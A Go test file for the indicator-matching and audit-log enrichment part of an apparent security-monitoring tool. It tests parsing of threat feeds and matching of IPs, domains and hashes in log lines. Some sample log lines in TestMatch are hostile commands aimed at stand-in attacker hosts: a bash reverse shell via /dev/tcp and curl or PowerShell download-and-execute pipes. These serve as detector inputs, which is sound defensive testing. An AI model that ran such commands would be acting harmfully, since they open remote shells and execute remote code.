package enrich

import (
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"yamori/internal/event"
	"yamori/internal/parse"
)

func TestParseFeeds(t *testing.T) {
	items, skipped := Parse("\uFEFF# Feed\n; comment\n// comment\n" +
		"198.51.100.7\n198.51.100.7 # again\n203.0.113.0/24\n::ffff:198.51.100.8\n2001:db8::1\n" +
		"\"2026-01-02 10:00:00\",\"198.51.100.9\",\"443\"\n" +
		"0.0.0.0 ads.example.com\nhxxps://user@Bad[.]Example.org:8443\nhxxps://user@Files[.]Example.org:8443/X?y\nhttp://198.51.100.11/m\n*.wild.example.net.\n" +
		"D41D8CD98F00B204E9800998ECF8427E\n198.51.100.10:4444\n" +
		"10.0.0.0/8\n192.168.1.1\n127.0.0.1\n0.0.0.0/0\nfirst_seen,ip\nnot an indicator\ncom\n")
	want := []string{"198.51.100.7", "203.0.113.0/24", "198.51.100.8", "2001:db8::1", "198.51.100.9", "ads.example.com",
		"bad.example.org", "files.example.org/X?y", "198.51.100.11", "wild.example.net", "d41d8cd98f00b204e9800998ecf8427e", "198.51.100.10"}
	if !slices.Equal(items, want) {
		t.Errorf("got  %q\nwant %q", items, want)
	}
	if len(skipped) != 7 {
		t.Errorf("skipped %q", skipped)
	}
}

func TestMatch(t *testing.T) {
	l := NewLists(map[string][]string{"nets": {"203.0.113.0/24", "2001:db8:1::/48"}, "names": {"bad.example", "files.example/a/Evil.ps1", "files.example/uc?id=5", "d41d8cd98f00b204e9800998ecf8427e", "198.51.100.7"}})
	for text, want := range map[string]string{
		"from 203.0.113.9 port 5":                        "203.0.113.9",
		"::ffff:203.0.113.9":                             "203.0.113.9",
		"bash -i >& /dev/tcp/198.51.100.7/4444":          "198.51.100.7",
		"connect 198.51.100.7:443, ok":                   "198.51.100.7",
		"src=2001:db8:1::5:":                             "2001:db8:1::5",
		"[2001:db8:1::5]:443":                            "2001:db8:1::5",
		"curl -s http://CDN.Bad.Example:80/x.sh|sh":      "bad.example",
		"iwr https://u@Files.example:443/a/Evil.ps1|iex": "files.example/a/Evil.ps1",
		"see 'http://files.example/uc?id=5'.":            "files.example/uc?id=5",
		"http://files.example/ http://files.example/uc?id=6 files.example/a/evil.ps1": "",
		"mail to a@bad.example.":                       "bad.example",
		"MD5=D41D8CD98F00B204E9800998ECF8427E,SHA1=00": "d41d8cd98f00b204e9800998ecf8427e",
		"notbad.example bad.example.org":               "",
		"203.0.114.9 198.51.100.70 2001:db8:2::5":      "",
	} {
		got, _, ok := l.Match(&event.Event{Message: text, Fields: map[string]any{}})
		if got != want || ok != (want != "") {
			t.Errorf("%q: %q, want %q", text, got, want)
		}
	}
	padded := &event.Event{Message: strings.Repeat("x ", maxScan), Fields: map[string]any{"src_ip": "198.51.100.7"}}
	if _, _, ok := l.Match(padded); !ok {
		t.Error("padding hides the source address")
	}
	if _, _, ok := (*Lists)(nil).Match(padded); ok {
		t.Error("nil lists match")
	}
}

func TestSenderCannotClaimAMatch(t *testing.T) {
	e := New()
	ev := &event.Event{Fields: map[string]any{List: "x", Indicator: "y"}}
	if e.Apply(ev); len(ev.Fields) != 0 {
		t.Errorf("%v", ev.Fields)
	}
}

func audited(t *testing.T, host, line string) *event.Event {
	t.Helper()
	ev, err := parse.Line("auditd", line, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	ev.Host = host
	return ev
}

func TestAuditRecordsAreJoined(t *testing.T) {
	e := New()
	call := audited(t, "web-1", `type=SYSCALL msg=audit(1788149481.123:42): arch=c000003e syscall=59 success=yes exit=0 ppid=9 pid=10 auid=1000 uid=0 tty=pts0 comm="insmod" exe="/usr/bin/kmod" key="modules"`+"\x1d"+`AUID="ayse" UID="root"`)
	e.Apply(call)
	exec := func(host, at string) *event.Event {
		ev := audited(t, host, `type=EXECVE msg=audit(`+at+`:42): argc=2 a0="insmod" a1="x.ko"`)
		e.Apply(ev)
		return ev
	}
	ev := exec("web-1", "1788149481.123")
	if ev.Fields["user"] != "ayse" || ev.Fields["exe"] != "/usr/bin/kmod" || ev.Fields["pid"] != "10" || ev.Fields["CommandLine"] != "insmod x.ko" {
		t.Errorf("not joined: %v", ev.Fields)
	}
	if ev := exec("web-2", "1788149481.123"); ev.Fields["user"] != nil {
		t.Error("joined with a record of another machine")
	}
	if ev := exec("web-1", "1788000000.123"); ev.Fields["user"] != nil {
		t.Error("joined with a record from before a reboot")
	}
	for i := range 3 * auditCalls {
		e.Apply(&event.Event{Source: event.LogSource{Service: "auditd"}, Fields: map[string]any{"type": "SYSCALL", "audit_id": fmt.Sprint(i)}})
	}
	if len(e.audit.calls) > auditCalls {
		t.Errorf("%d calls remembered", len(e.audit.calls))
	}
}

func BenchmarkMatch(b *testing.B) {
	items := make([]string, 100_000)
	for i := range items {
		items[i] = fmt.Sprintf("host%d.example.com", i)
	}
	l := NewLists(map[string][]string{"x": items, "n": {"203.0.113.0/24", "198.51.0.0/16"}})
	ev, _ := parse.Line("syslog", "Dec 24 10:00:00 web-1 sshd[1]: Failed password for invalid user admin from 192.0.2.4 port 51234 ssh2", time.Now())
	for b.Loop() {
		l.Match(ev)
	}
}

// Whatever a feed contains, reading it must not fail, and every entry that is kept must be
// found again in a log line.
func FuzzLists(f *testing.F) {
	f.Add("198.51.100.7\nhxxp://bad[.]example/x\n2001:db8::1\n203.0.113.0/24")
	f.Add("\"a\",\"::ffff:198.51.100.7:80\"\n[2001:db8::]:1 x.xn--p1ai")
	f.Fuzz(func(t *testing.T, text string) {
		items, _ := Parse(text)
		l := NewLists(map[string][]string{"x": items})
		for _, it := range items {
			word, _, _ := strings.Cut(it, "/")
			if _, err := netip.ParsePrefix(it); err != nil && word != it {
				word = "http://" + it
			}
			if _, _, ok := l.Match(&event.Event{Message: "to " + word + " now"}); !ok {
				t.Fatalf("%q is listed but not found", it)
			}
		}
		l.Match(&event.Event{Message: text})
	})
}
